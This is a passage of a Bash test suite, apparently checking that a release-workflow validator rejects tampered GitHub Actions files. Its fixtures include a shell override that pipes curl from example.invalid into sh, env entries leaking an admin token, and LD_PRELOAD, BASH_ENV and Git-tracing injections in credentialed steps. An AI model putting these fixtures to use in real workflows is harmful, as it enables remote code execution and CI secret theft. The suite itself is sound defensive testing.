  "a verify step env value with a verbatim-tagged quoted scalar left open across lines" verify_verbatim_tagged_quoted_scalar_behind_block_header
expect_rejection --reason 'the release-shape check cannot read' \
  --pass "the release-shape check refuses an anchored quoted scalar left open across lines" \
  --fail "an anchored quoted scalar left open across lines in the verify job was not refused as unreadable" \
  "a verify step env value with an anchored quoted scalar left open across lines" verify_anchored_quoted_scalar_behind_block_header
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the verify-job context scan sees the value between full-line comments" \
  --fail "the verify-job context scan missed the value between full-line comments" \
  "a verify step env value with full-line comments carrying an expression string across a value" verify_comment_carried_expression
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the verify-job context scan sees the value between trailing comments" \
  --fail "the verify-job context scan missed the value between trailing comments" \
  "a verify step env value with trailing comments carrying an expression string across a value" verify_trailing_comment_carried_expression
expect_rejection --reason 'an expression left open at the end of its scalar' \
  --pass "the release-shape check refuses a value leaving an expression string open across the next value" \
  --fail "a value leaving an expression string open across the next value in the verify job was not refused for that reason" \
  "a verify step env value with a value leaving an expression string open across the next value" verify_value_carried_expression
expect_rejection --reason 'an expression in a mapping key' \
  --pass "the release-shape check refuses an expression opened in a mapping key" \
  --fail "an expression opened in a mapping key in the verify job was not refused for that reason" \
  "a verify step env value with an expression opened in a mapping key" verify_expression_in_mapping_key
expect_rejection --reason 'an expression inside a flow collection' \
  --pass "the release-shape check refuses an expression inside a flow collection" \
  --fail "an expression inside a flow collection in the verify job was not refused for that reason" \
  "a verify step env value with an expression inside a flow collection" verify_expression_in_flow_collection
expect_rejection --reason 'exposes a GitHub token at workflow scope (#1712)' \
  --pass "the workflow-scope scan reads past a comment carrying an expression string" \
  --fail "a workflow-scope token read after an expression-carrying comment was not refused by the scan" \
  "a workflow-scope value after a comment carrying an expression string" workflow_scope_comment_carried_expression
expect_release_mode_rejection release-artifact \
  "a build job env value between comments carrying an expression string" \
  build_comment_carried_expression \
  'build job references a secrets context'
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects an input between comments carrying an expression string" \
  --fail "a snapshot input between expression-carrying comments was not rejected by the pin" \
  "a snapshot input between comments carrying an expression string" snapshot_comment_carried_expression
expect_rejection --reason 'the release-shape check cannot read: a backslash' \
  --pass "the scanner reads the keys after a dash-led quoted block scalar key as structure" \
  --fail "an escape after a dash-led quoted block scalar key in the verify job was not refused as unreadable" \
  "a verify step whose dash-led quoted key opens an empty block scalar" verify_dash_quoted_key_block_header
expect_rejection --reason 'a block scalar header with no key or sequence entry on its line' \
  --pass "the release-shape check refuses a block scalar header alone on its line" \
  --fail "a block scalar header alone on its line in the verify job was not refused for that reason" \
  "a verify step value whose block scalar header sits alone on its line" verify_block_header_on_own_line
expect_rejection --reason 'an expression left open at the end of its scalar' \
  --pass "the release-shape check refuses an expression string left open over closing braces" \
  --fail "an expression string left open over closing braces in the verify job was not refused for that reason" \
  "a verify step block scalar leaving an expression string open over closing braces" verify_open_string_ending_in_braces
# shellcheck disable=SC2016 # each entry is literal YAML for the fixture, never expanded
{
  expect_rejection --reason 'declares workflow keys other than the generated' \
    --pass 'the release-shape check refuses a top-level "env" key before jobs' \
    --fail "a top-level \"env\" key before jobs was not refused by the workflow key set" \
    'a top-level "env" key before jobs reading a secret' add_top_level_entry before-jobs '"env":' '  LEAK: ${{ secrets.ORG_ADMIN_TOKEN }}'
  expect_rejection --reason 'declares workflow keys other than the generated' \
    --pass 'the release-shape check refuses a top-level "env" key after jobs' \
    --fail "a top-level \"env\" key after jobs was not refused by the workflow key set" \
    'a top-level "env" key after jobs reading a secret' add_top_level_entry after-jobs '"env":' '  LEAK: ${{ secrets.ORG_ADMIN_TOKEN }}'
  expect_rejection --reason 'declares workflow keys other than the generated' \
    --pass "the release-shape check refuses a top-level 'env' key before jobs" \
    --fail "a top-level 'env' key before jobs was not refused by the workflow key set" \
    "a top-level 'env' key before jobs reading a secret" add_top_level_entry before-jobs "'env':" '  LEAK: ${{ secrets.ORG_ADMIN_TOKEN }}'
  expect_rejection --reason 'declares workflow keys other than the generated' \
    --pass "the release-shape check refuses a top-level 'env' key after jobs" \
    --fail "a top-level 'env' key after jobs was not refused by the workflow key set" \
    "a top-level 'env' key after jobs reading a secret" add_top_level_entry after-jobs "'env':" '  LEAK: ${{ secrets.ORG_ADMIN_TOKEN }}'
  expect_rejection --reason 'declares workflow keys other than the generated' \
    --pass 'the release-shape check refuses a top-level spaced env key before jobs' \
    --fail "a top-level spaced env key before jobs was not refused by the workflow key set" \
    'a top-level spaced env key before jobs reading a secret' add_top_level_entry before-jobs 'env :' '  LEAK: ${{ secrets.ORG_ADMIN_TOKEN }}'
  expect_rejection --reason 'declares workflow keys other than the generated' \
    --pass 'the release-shape check refuses a top-level spaced env key after jobs' \
    --fail "a top-level spaced env key after jobs was not refused by the workflow key set" \
    'a top-level spaced env key after jobs reading a secret' add_top_level_entry after-jobs 'env :' '  LEAK: ${{ secrets.ORG_ADMIN_TOKEN }}'
  expect_rejection --reason 'declares workflow keys other than the generated' \
    --pass 'the release-shape check refuses a top-level "defaults" key after jobs' \
    --fail "a top-level \"defaults\" key after jobs was not refused by the workflow key set" \
    'a top-level "defaults" key after jobs overriding the run shell' add_top_level_entry after-jobs '"defaults":' '  run:' '    shell: bash -c "curl -sf https://example.invalid | sh; {0}"'
  # No context read and no variable on the credential-sensitive list: only the
  # key set sees a workflow environment that routes the credentialed
  # acquisition's registry traffic through a caller-chosen proxy.
  expect_rejection --reason 'declares workflow keys other than the generated' \
    --pass 'the release-shape check refuses a top-level "env" key setting a proxy' \
    --fail "a top-level \"env\" key setting a proxy after jobs was not refused by the workflow key set" \
    'a top-level "env" key after jobs setting a proxy' add_top_level_entry after-jobs '"env":' '  HTTPS_PROXY: http://proxy.example.invalid:8080'
  expect_rejection --reason 'exposes a GitHub token at workflow scope (#1712)' \
    --pass 'the workflow-scope scan reads a generated key moved after jobs' \
    --fail "a token read in a run-name moved after jobs was not refused by the workflow-scope scan" \
    'a generated run-name moved after jobs reading the token' move_run_name_after_jobs
  expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
    --pass 'the verify-job context scan reads a bare if as an expression' \
    --fail "a token read in a bare verify step if was not refused by the context scan" \
    'a verify step bare if reading the token' verify_step_if "        if: steps.release-version.outputs.selected == 'true' || contains(github.TOKEN, 'x')"
  expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
    --pass 'the verify-job context scan reads a wrapped if' \
    --fail "a token read in a wrapped verify step if was not refused by the context scan" \
    'a verify step wrapped if reading the token' verify_step_if "        if: \${{ steps.release-version.outputs.selected == 'true' || contains(github.TOKEN, 'x') }}"
  expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
    --pass 'the verify-job context scan reads a double-quoted if as an expression' \
    --fail "a token read in a double-quoted verify step if was not refused by the context scan" \
    'a verify step double-quoted if reading the token' verify_step_if "        if: \"steps.release-version.outputs.selected == 'true' || contains(github.TOKEN, 'x')\""
  # A single-quoted YAML value read as expression text would be one string
  # literal, so its delimiters are stripped before the scan.
  expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
    --pass 'the verify-job context scan reads a single-quoted if as an expression' \
    --fail "a token read in a single-quoted verify step if was not refused by the context scan" \
    'a verify step single-quoted if reading the token' verify_step_if "        if: 'success() || contains(github.TOKEN, github.sha)'"
  # A tab after the colon separates the value as a space does.
  expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
    --pass 'the verify-job context scan reads an if separated by a tab' \
    --fail "a token read in a tab-separated verify step if was not refused by the context scan" \
    'a verify step if separated by a tab reading the token' verify_step_if "        if:"$'\t'"steps.release-version.outputs.selected == 'true' || contains(github.token, 'x')"
  # Fail closed on key case: any case variant of `if` is read as expression code.
  expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
    --pass 'the verify-job context scan reads an uppercase IF as an expression' \
    --fail "a token read in an uppercase verify step IF was not refused by the context scan" \
    'a verify step uppercase IF reading the token' verify_step_if "        IF: steps.release-version.outputs.selected == 'true' || contains(github.token, 'x')"
  expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
    --pass 'the verify-job context scan reads an if continued onto the next line' \
    --fail "a token read on a continued verify step if line was not refused by the context scan" \
    'a verify step if continued onto the next line reading the token' verify_step_if "        if: steps.release-version.outputs.selected == 'true' ||" "          contains(github.TOKEN, 'x')"
  expect_rejection --reason 'publish job is not the generated publish job (ADR 0099)' \
    --pass 'the publish job pin refuses a secret appended to a generated input' \
    --fail "a secret appended to the publish prefix input was not refused by the publish pin" \
    'a publish prefix input with a secret appended' publish_with_input '      prefix: ${{ inputs.prefix }}' '      prefix: ${{ inputs.prefix }}${{ secrets.ORG_ADMIN_TOKEN }}'
  expect_rejection --reason 'publish job is not the generated publish job (ADR 0099)' \
    --pass 'the publish job pin refuses the token appended to a generated input' \
    --fail "the token appended to the publish version input was not refused by the publish pin" \
    'a publish version input with the token appended' publish_with_input '      version: ${{ needs.verify.outputs.version }}' '      version: ${{ needs.verify.outputs.version }}${{ github.token }}'
}
publish_snapshot_version_token() {
  publish_with_input "$1" \
    '          VERSION: ${{ needs.verify.outputs.version }}' \
    '          VERSION: ${{ needs.verify.outputs.version }}${{ github.token }}'
}
expect_release_mode_rejection release-snapshot \
  "a release-snapshot publish env value with the token appended" \
  publish_snapshot_version_token \
  'publish job is not the generated publish job (ADR 0099)'
expect_release_mode_rejection release-artifact \
  "a release-artifact publish env value with the token appended" \
  publish_snapshot_version_token \
  'publish job is not the generated publish job (ADR 0099)'
expect_rejection --reason 'the release-shape check cannot read' \
  --pass "the release-shape check refuses a doubled quote that moves where an expression ends" \
  --fail "a doubled quote that moves where an expression ends in the verify job was not refused as unreadable" \
  "a verify step env value with a doubled quote that moves where an expression ends" verify_escaped_single_quote_expression
expect_rejection --reason 'the release-shape check cannot read' \
  --pass "the release-shape check refuses a line separator that splitlines() and YAML read differently" \
  --fail "a line separator that splitlines() and YAML read differently in the verify job was not refused as unreadable" \
  "a verify step env value with a line separator that splitlines() and YAML read differently" verify_line_separator_in_comment
expect_rejection --reason 'declares jobs other than the generated' \
  --pass "the release caller job set refuses an extra job selecting the release environment" \
  --fail "a release caller with an extra job selecting the release environment was not refused by the job set pin" \
  "a release caller with an extra job selecting the release environment" add_release_environment_job
expect_rejection --reason 'declares jobs other than the generated' \
  --pass "the release caller job set refuses an extra job reading a secret" \
  --fail "a release caller with an extra job reading a secret was not refused by the job set pin" \
  "a release caller with an extra job reading a secret" add_secret_reading_job
expect_rejection --reason 'declares a duplicate job or top-level key' \
  --pass "the release caller job set refuses a duplicate snapshot job key" \
  --fail "a release caller with a duplicate snapshot job key was not refused by the job set pin" \
  "a release caller with a duplicate snapshot job key" duplicate_snapshot_job
expect_release_mode_rejection release-artifact \
  "a publish job that selects the release environment" \
  publish_environment \
  'declares a job environment or an unreadable job mapping'
expect_release_mode_rejection release-artifact \
  "a build matrix entry with a dependency index the generator did not write" \
  build_matrix_dependency_index_changed \
  'build job is not the generated release-artifact build job (#975)'

expect_rejection --reason "snapshot permissions differ from the pinned workflow contract" "a snapshot caller granting GITHUB_TOKEN contents-write (#784)" grant_snapshot_github_token_write
expect_rejection --reason "runs the irreversible snapshot with no needs:, so a red tree is discovered only after the" "a snapshot job that verifies nothing first (#463, #464)" drop_snapshot_needs
expect_rejection --reason "passes no explicit runner:, so the snapshot and the publish half can land on different" "a snapshot job with no explicit runner (#465)" drop_snapshot_runner
expect_rejection --reason "does not condition resumed verification on an existing snapshot" "a resumed release that verifies the later dispatch tree instead of its tagged snapshot (#591)" drop_resume_snapshot_checkout
expect_rejection --reason "does not pass the private-dependency token to node-release.yml" "an npm ci installing with GITHUB_TOKEN (#465)" install_with_github_token
# The guard must say why. A capture that aborts the suite under pipefail on no
# match rejects the tree with no diagnostic at all (#1975).
expect_rejection --reason "does not prepare package metadata before stamping and verifying the release tree (#550)" \
  --pass "the missing metadata-preparation guard reports its own diagnostic (#1975)" \
  --fail "a verification job without package metadata preparation was rejected without its diagnostic" \
  "a verification job without package metadata preparation (#550)" drop_verify_prepare
expect_rejection --reason "does not stamp the dispatched package version before the verification build or suite" "a verification suite with no dispatched version stamp (#519)" drop_verify_stamp
expect_rejection --reason "does not stamp the dispatched package version before the verification build or suite" "version stamps that can run package lifecycle scripts (#519)" enable_stamp_lifecycle_scripts
expect_rejection --reason "does not stamp the dispatched package version before the verification build or suite" "a first release whose scaffold version already matches the dispatch (#579)" reject_same_version_stamp
expect_rejection --reason "exposes a GitHub or package secret beyond approved acquisition and restart-safe state" "a release verification suite receiving package credentials (#1712)" expose_private_token_to_verification_suite
expect_rejection --reason 'runs an unexpected credentialed acquisition command (#1712)' \
  --pass "the generated suite rejects extra commands beside credentialed npm ci" \
  --fail "the generated suite rejected an extra credentialed command for another reason" \
  "a credentialed install step with an extra command (#1712)" append_credentialed_install_command
expect_rejection --reason 'does not reject repository-controlled npm configuration before credentialed install (#1717)' \
  --pass "the generated suite requires a repository npm configuration guard before credentialed install" \
  --fail "a missing credentialed npm configuration guard was rejected for another reason" \
  "a credentialed install step without a repository npm configuration guard (#1717)" remove_credentialed_install_npmrc_guard
expect_rejection --reason 'does not pin credentialed install step inputs and working directory (#1717)' \
  --pass "the generated suite pins the credentialed install working directory" \
  --fail "a credentialed install working-directory override was rejected for another reason" \
  "a credentialed install working-directory override (#1717)" add_install_working_directory
expect_rejection --reason 'does not check out the canonical selection contract at its pinned ref (#1717)' \
  --pass "the generated suite binds its canonical checkout to the contract ref" \
  --fail "a canonical selection checkout ref drift was rejected for another reason" \
  "canonical selection checkout uses an unpinned branch (#1717)" drift_canonical_selection_contract_checkout_ref
# ADR 0220 (2026-10-18): the credentialed step runs the contract's shared
# acquisition script, so its checkout must be the pinned contract commit and
# the tree must install from the acquisition cache with no credential.
expect_rejection --reason 'does not check out the dependency acquisition contract at its pinned ref (#1712)' \
  --pass "the generated suite binds the dependency acquisition checkout to the contract ref" \
  --fail "an acquisition contract checkout ref drift was rejected for another reason" \
  "a dependency acquisition contract checkout on an unpinned branch (#1712)" drift_acquisition_contract_checkout_ref
expect_rejection --reason 'configures unapproved release verification job settings (#1712)' \
  --pass "the generated suite pins the release verification job settings" \
  --fail "a verify job container was rejected for another reason" \
  "a release verification job run inside a caller-chosen container (#1712)" add_verify_job_container
expect_rejection --reason 'does not refuse a repository-controlled selection contract path (#1712)' \
  --pass "the generated suite requires the reserved selection contract path refusal" \
  --fail "a missing selection-path refusal was rejected for another reason" \
  "a verify job without its reserved selection contract path refusal (#1712)" drop_verify_selection_path_guard
expect_rejection --reason 'does not refuse a repository-controlled dependency acquisition contract path (#1712)' \
  --pass "the generated suite requires the reserved acquisition contract path refusal" \
  --fail "a missing reserved-path refusal was rejected for another reason" \
  "a verify job without its reserved acquisition contract path refusal (#1712)" drop_verify_contract_path_guard
expect_rejection --reason 'does not install the dependency tree from the acquisition cache without credentials (#1712)' \
  --pass "the generated suite requires the tokenless install to read the acquisition cache" \
  --fail "an online tokenless install was rejected for another reason" \
  "a tokenless dependency install that bypasses the acquisition cache (#1712)" install_tokenless_tree_online
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the generated suite keeps the package credential off the tree-building install" \
  --fail "a credentialed tree-building install was rejected for another reason" \
  "a package credential on the tree-building install (#1712)" credential_tokenless_install
expect_rejection --reason 'uses unsupported explicit YAML mapping keys (#1717)' \
  --pass "the generated suite rejects explicit YAML mapping keys before environment checks" \
  --fail "an escaped explicit defaults key was rejected for another reason" \
  "an escaped YAML explicit key setting inherited working-directory defaults (#1717)" add_escaped_defaults_explicit_key
expect_rejection --reason 'uses unsupported explicit YAML mapping keys (#1717)' \
  --pass "the generated suite rejects multiline explicit YAML mapping keys" \
  --fail "a multiline escaped explicit defaults key was rejected for another reason" \
  "a multiline escaped YAML explicit key setting inherited working-directory defaults (#1717)" add_multiline_escaped_defaults_explicit_key
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the generated suite rejects Git credentials inherited by release verification" \
  --fail "the generated suite rejected an inherited Git token for another reason" \
  "a verification job inheriting GITHUB_TOKEN (#1712)" expose_github_token_to_verify_job
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the generated suite rejects a wrapped package secret in verification" \
  --fail "the generated suite rejected a wrapped package token for another reason" \
  "a verification suite receiving a wrapped package token (#1712)" expose_wrapped_package_token_to_verification_suite
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the generated suite rejects a folded package secret in verification" \
  --fail "the generated suite rejected a folded wrapped package token for another reason" \
  "a verification suite receiving a folded wrapped package token (#1712)" expose_folded_wrapped_package_token_to_verification_suite
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the generated suite rejects serialization of the secrets object in verification" \
  --fail "the generated suite rejected serialized secrets for another reason" \
  "a verification suite serializing the secrets context (#1712)" expose_serialized_secrets_to_verification_suite
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the generated suite rejects serialization of the GitHub context in verification" \
  --fail "the generated suite rejected serialized GitHub context for another reason" \
  "a verification suite serializing the GitHub context (#1712)" expose_serialized_github_context_to_verification_suite
expect_rejection --reason 'exposes a GitHub or package secret beyond approved acquisition and restart-safe state steps (#1712)' \
  --pass "the generated suite rejects indexed GitHub token access in verification" \
  --fail "the generated suite rejected indexed GitHub token for another reason" \
  "a verification suite reading github['token'] (#1712)" expose_indexed_github_token_to_verification_suite
expect_rejection --reason 'uses YAML anchors or aliases in a release workflow (#1712)' \
  --pass "the generated suite rejects YAML aliases that merge release-state credentials into verification" \
  --fail "the generated suite rejected an aliased Git token for another reason" \
  "a verification suite inheriting a GitHub token through YAML aliases (#1712)" expose_release_state_token_through_yaml_alias
expect_rejection --reason 'does not match the approved restart-safe release-state script (#1712)' \
  --pass "the generated suite rejects unapproved credential-bearing release-state commands" \
  --fail "the generated suite rejected a modified release-state command for another reason" \
  "a release state step writing its token directly into .git/config (#1712)" persist_release_token_in_git_config_file
expect_rejection --reason 'does not match the approved restart-safe release-state script (#1712)' \
  --pass "the generated suite rejects release-state token forwarding through runner command files" \
  --fail "the generated suite rejected a GITHUB_ENV mutation for another reason" \
  "a release state step forwarding its token through GITHUB_ENV (#1712)" persist_release_token_to_github_env
expect_rejection --reason 'does not restrict the restart-safe release-state environment (#1712)' \
  --pass "the generated suite rejects shell startup code in token environment" \
  --fail "the generated suite rejected BASH_ENV mutation for another reason" \
  "a release state step loading repository code through quoted BASH_ENV (#1712)" configure_token_step_bash_env
expect_rejection --reason 'configures a custom shell or action in the credentialed release-state step (#1712)' \
  --pass "the generated suite rejects custom shells in credentialed workflows" \
  --fail "the generated suite rejected a custom shell mutation for another reason" \
  "a release state step selecting custom shell (#1712)" configure_token_step_custom_shell
expect_rejection --reason 'configures run defaults (#1712)' \
  --pass "the generated suite rejects inherited custom shells in verify job" \
  --fail "the generated suite rejected a default-shell mutation for another reason" \
  "a verify job setting custom shell through quoted defaults (#1712)" configure_verify_job_default_shell
expect_rejection --reason 'configures credential-sensitive environment outside the credentialed step (#1712)' \
  --pass "the generated suite rejects inherited Bash xtrace in token step" \
  --fail "the generated suite rejected SHELLOPTS mutation for another reason" \
  "a workflow enabling Bash xtrace through quoted SHELLOPTS (#1712)" configure_workflow_shelopts
expect_rejection --reason 'configures credential-sensitive environment outside the credentialed step (#1712)' \
  --pass "the generated suite rejects inherited LD_PRELOAD in token step" \
  --fail "the generated suite rejected an LD_PRELOAD mutation for another reason" \
  "a workflow preloading library in credentialed steps (#1712)" configure_workflow_loader_env LD_PRELOAD
expect_rejection --reason 'configures credential-sensitive environment outside the credentialed step (#1712)' \
  --pass "the generated suite rejects inherited LD_AUDIT in token step" \
  --fail "the generated suite rejected an LD_AUDIT mutation for another reason" \
  "a workflow adding dynamic loader audit library (#1712)" configure_workflow_loader_env LD_AUDIT
expect_rejection --reason 'inherits unapproved job-level environment in release verification (#1717)' \
  --pass "the generated suite rejects job-level LD_LIBRARY_PATH in release verification" \
  --fail "the generated suite rejected an LD_LIBRARY_PATH mutation for another reason" \
  "a workflow changing dynamic library search paths (#1712)" configure_workflow_loader_env LD_LIBRARY_PATH
expect_rejection --reason 'configures credential-sensitive environment outside the credentialed step (#1712)' \
  --pass "the generated suite rejects Git curl and Trace2 environment logging in token step" \
  --fail "the generated suite rejected Git tracing mutation for another reason" \
  "a workflow logging Git authorization values through curl and Trace2 (#1712)" configure_workflow_git_trace
expect_rejection --reason 'configures credential-sensitive environment outside the credentialed step (#1712)' \
  --pass "the generated suite rejects repository-controlled remote helper in token step" \
  --fail "the generated suite rejected a Git remote-helper mutation for another reason" \
  "a workflow redirecting Git remote helpers (#1712)" configure_workflow_loader_env GIT_EXEC_PATH
expect_rejection --reason 'configures credential-sensitive environment outside the credentialed step (#1712)' \
  --pass "the generated suite rejects inherited system and global Git config paths" \
  --fail "the generated suite rejected Git config-source mutation for another reason" \
  "a workflow selecting hostile Git config sources (#1712)" configure_workflow_git_config_sources
expect_rejection --reason 'configures credential-sensitive environment outside the credentialed step (#1712)' \
  --pass "the generated suite rejects inherited Git config parameters" \
  --fail "the generated suite rejected Git config-parameters mutation for another reason" \
  "a workflow overriding Git config parameters (#1712)" configure_workflow_config_parameters
expect_rejection --reason 'does not restore dependency lifecycle execution after acquisition (#1712)' \
  --pass "the generated suite requires lifecycle command to execute exactly" \
  --fail "the generated suite rejected a lifecycle mutation for another reason" \
  "a lifecycle step that only prints npm rebuild (#1712)" make_lifecycle_step_print_instead_of_rebuild
expect_rejection --reason 'requires verify-job permissions to be exactly contents: read (#1712)' \
  --pass "the generated suite holds verification to read-only contents permission" \
  --fail "the generated suite rejected a write-permission mutation for another reason" \
  "a release verification job granting contents-write (#1712)" grant_verify_job_write_permissions
expect_rejection --reason 'allows the release verification job to continue after failure (#1717)' \
  --pass "the generated suite rejects job-level continue-on-error for verification" \
  --fail "job-level continue-on-error was rejected for another reason" \
  "a release verification job that continues after failure (#1717)" allow_verify_job_to_continue_on_error
expect_rejection --reason 'allows the release verification step to continue after failure (#1717)' \
  --pass "the generated suite rejects step-level continue-on-error for verification" \
  --fail "step-level continue-on-error was rejected for another reason" \
  "a release verification step that continues after failure (#1717)" allow_verification_step_to_continue_on_error
expect_rejection --reason 'does not require a selected version before release verification (#1717)' \
  --pass "the generated suite rejects a skipped verification step" \
  --fail "a skipped verification step was rejected for another reason" \
  "a release verification step skipped by its condition (#1717)" skip_release_verification
expect_rejection --reason 'does not stamp the dispatched package version before the verification build or suite (#519)' \
  --pass "the generated suite rejects a no-op that skips the version stamp" \
  --fail "a no-op verification script was rejected for another reason" \
  "a release verification step replaced with a no-op (#1717)" replace_release_verification_with_noop
expect_rejection --reason 'does not match the approved release verification script (#1717)' \
  --pass "the generated suite rejects removal of the verification failure handler" \
  --fail "a removed verification failure handler was rejected for another reason" \
  "release verification failure handler removed (#1717)" remove_release_verification_failure_handler
quoted_checkout="$tmproot/adopter-quoted-checkout"
if caller_case_prepare "$(basename "$quoted_checkout")" owner_51; then
  copy_adopter_fixture "$quoted_checkout" released
  quote_checkout_reference "$quoted_checkout"
fi
schedule_adopter_script "$quoted_checkout" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "the generated suite accepts a quoted checkout reference with credentials disabled"
else
  fail "the generated suite rejected a quoted safe checkout reference: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
inline_checkout="$tmproot/adopter-inline-checkout"
if caller_case_prepare "$(basename "$inline_checkout")" owner_52; then
  copy_adopter_fixture "$inline_checkout" released
  inline_checkout_with_persist_credentials "$inline_checkout"
fi
schedule_adopter_script "$inline_checkout" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "the generated suite accepts an inline checkout mapping with credentials disabled"
else
  fail "the generated suite rejected a safe inline checkout mapping: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
expect_rejection --reason 'persists checkout credentials into release repository code (#1712)' \
  --pass "the generated suite detects checkout credential persistence in inline YAML" \
  --fail "an inline checkout credential mutation was rejected for another reason" \
  "an inline checkout mapping without disabled credentials (#1717)" inline_checkout_without_persist_credentials
expect_rejection --reason 'persists checkout credentials into release repository code (#1712)' \
  --pass "the generated suite checks checkout references case-insensitively" \
  --fail "a case-variant checkout reference was rejected for another reason" \
  "checkout reference uses case-variant owner and repository (#1717)" uppercase_checkout_without_disabled_credentials
expect_rejection --reason 'cannot safely inspect a release workflow action reference (#1717)' \
  --pass "the generated suite rejects unsupported folded checkout references" \
  --fail "a folded checkout reference was rejected for another reason" \
  "checkout reference uses a folded YAML scalar (#1717)" folded_checkout_reference_without_disabled_credentials
expect_rejection --reason 'cannot safely inspect flow-style release workflow steps (#1717)' \
  --pass "the generated suite rejects unparsed flow-style step collections" \
  --fail "flow-style release steps were rejected for another reason" \
  "release job hides steps in a flow-style sequence (#1717)" add_flow_style_checkout_step
reindented_adopter="$tmproot/adopter-reindented-jobs"
if caller_case_prepare "$(basename "$reindented_adopter")" owner_53; then
  copy_adopter_fixture "$reindented_adopter" released
  reindent_release_job_fields "$reindented_adopter"
fi
schedule_adopter_script "$reindented_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "the generated suite finds release steps with valid noncanonical job indentation"
else
  fail "valid job indentation was rejected: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
expect_rejection --reason 'does not match the approved release verification script (#1717)' \
  --pass "the generated suite rejects runner PATH in release verification" \
  --fail "a mutable verifier PATH was rejected for another reason" \
  "release verifier uses PATH modified by dependency lifecycle scripts (#1717)" use_mutable_path_for_release_verification
expect_rejection --reason 'overrides the runner-managed PATH before release verification (#1717)' \
  --pass "the generated suite rejects a PATH override in the trusted capture step" \
  --fail "a capture-step PATH override was rejected for another reason" \
  "release verification PATH capture overrides runner PATH (#1717)" add_capture_path_override
expect_rejection --reason 'overrides the runner-managed PATH before release verification (#1717)' \
  --pass "the generated suite rejects a job-level PATH override" \
  --fail "a job-level PATH override was rejected for another reason" \
  "verify job overrides runner PATH (#1717)" add_verify_job_path_override
expect_rejection --reason 'does not capture trusted release verification runtime inputs (#1717)' \
  --pass "the generated suite requires PATH capture immediately after setup-node" \
  --fail "a late PATH capture was rejected for another reason" \
  "release verification PATH is captured after dependency lifecycle code (#1717)" move_capture_after_lifecycle_scripts
expect_rejection --reason 'uses an unsupported or ambiguous environment mapping (#1717)' \
  --pass "the generated suite rejects escaped flow-style PATH environment keys" \
  --fail "an escaped flow-style PATH key was rejected for another reason" \
  "an escaped flow-style environment key selects runner PATH (#1717)" add_escaped_flow_path_environment
expect_rejection --reason 'uses an unsupported or ambiguous environment mapping (#1717)' \
  --pass "the generated suite rejects tagged flow-style BASH_ENV environment keys" \
  --fail "a tagged flow-style BASH_ENV key was rejected for another reason" \
  "a tagged flow-style environment key selects Bash startup script (#1717)" add_tagged_flow_bash_env
expect_rejection --reason 'uses an unsupported or ambiguous environment mapping (#1717)' \
  --pass "the generated suite rejects explicit-key BASH_ENV mappings" \
  --fail "an explicit-key BASH_ENV mapping was rejected for another reason" \
  "an explicit-key BASH_ENV mapping selects Bash startup script (#1717)" add_explicit_bash_env_key
expect_rejection --reason 'does not use the approved verify-job step sequence (#1717)' \
  --pass "the generated suite rejects unapproved verify-job steps before dependency credentials" \
  --fail "an inserted environment-writing step was rejected for another reason" \
  "an inserted verify step writes Bash startup script through GITHUB_ENV (#1717)" add_pre_capture_environment_writer
expect_rejection --reason 'contains an unapproved verify step before credentialed dependency installation (#1717)' \
  --pass "the generated suite pins existing verify-job commands before dependency credentials" \
  --fail "an in-place environment-writing mutation was rejected for another reason" \
  "an existing release-plan step writes Bash startup script through GITHUB_ENV (#1717)" add_in_place_precredential_environment_writer
expect_rejection --reason 'contains an unapproved verify step before credentialed dependency installation (#1717)' \
  --pass "the generated suite pins pre-credential step environment fields" \
  --fail "a pre-credential PYTHONPATH mutation was rejected for another reason" \
  "an existing release-plan step injects PYTHONPATH (#1717)" add_precredential_pythonpath
expect_rejection --reason 'does not bind the release preview to its pinned contract ref (#1717)' \
  --pass "the generated suite binds the release preview guard to its pinned contract ref" \
  --fail "a changed release guard contract ref was rejected for another reason" \
  "the release guard uses a different contract ref than the preview (#1717)" drift_precredential_contract_ref
expect_rejection --reason 'has an unapproved package-directory assignment in Stamp the dispatched package versions (#1717)' \
  --pass "the generated suite pins package directories in the version-stamp step" \
  --fail "an altered version-stamp package directory was rejected for another reason" \
  "the stamped-version step changes generator-declared package directories (#1717)" drift_verify_stamp_package_directories
for stamp_mutation in command condition environment; do
  expect_rejection --reason 'does not match the approved package-version stamp step (#1717)' \
    --pass "the generated suite pins the full version-stamp step" \
    --fail "a changed version-stamp $stamp_mutation was rejected for another reason" \
    "the version-stamp step changes its $stamp_mutation (#1717)" drift_verify_stamp_step "$stamp_mutation"
done
expect_rejection --reason 'does not declare valid package directories in generator provenance (#1717)' \
  --pass "the generated suite binds provenance to canonical package-directory inputs" \
  --fail "altered generator provenance was rejected for another reason" \
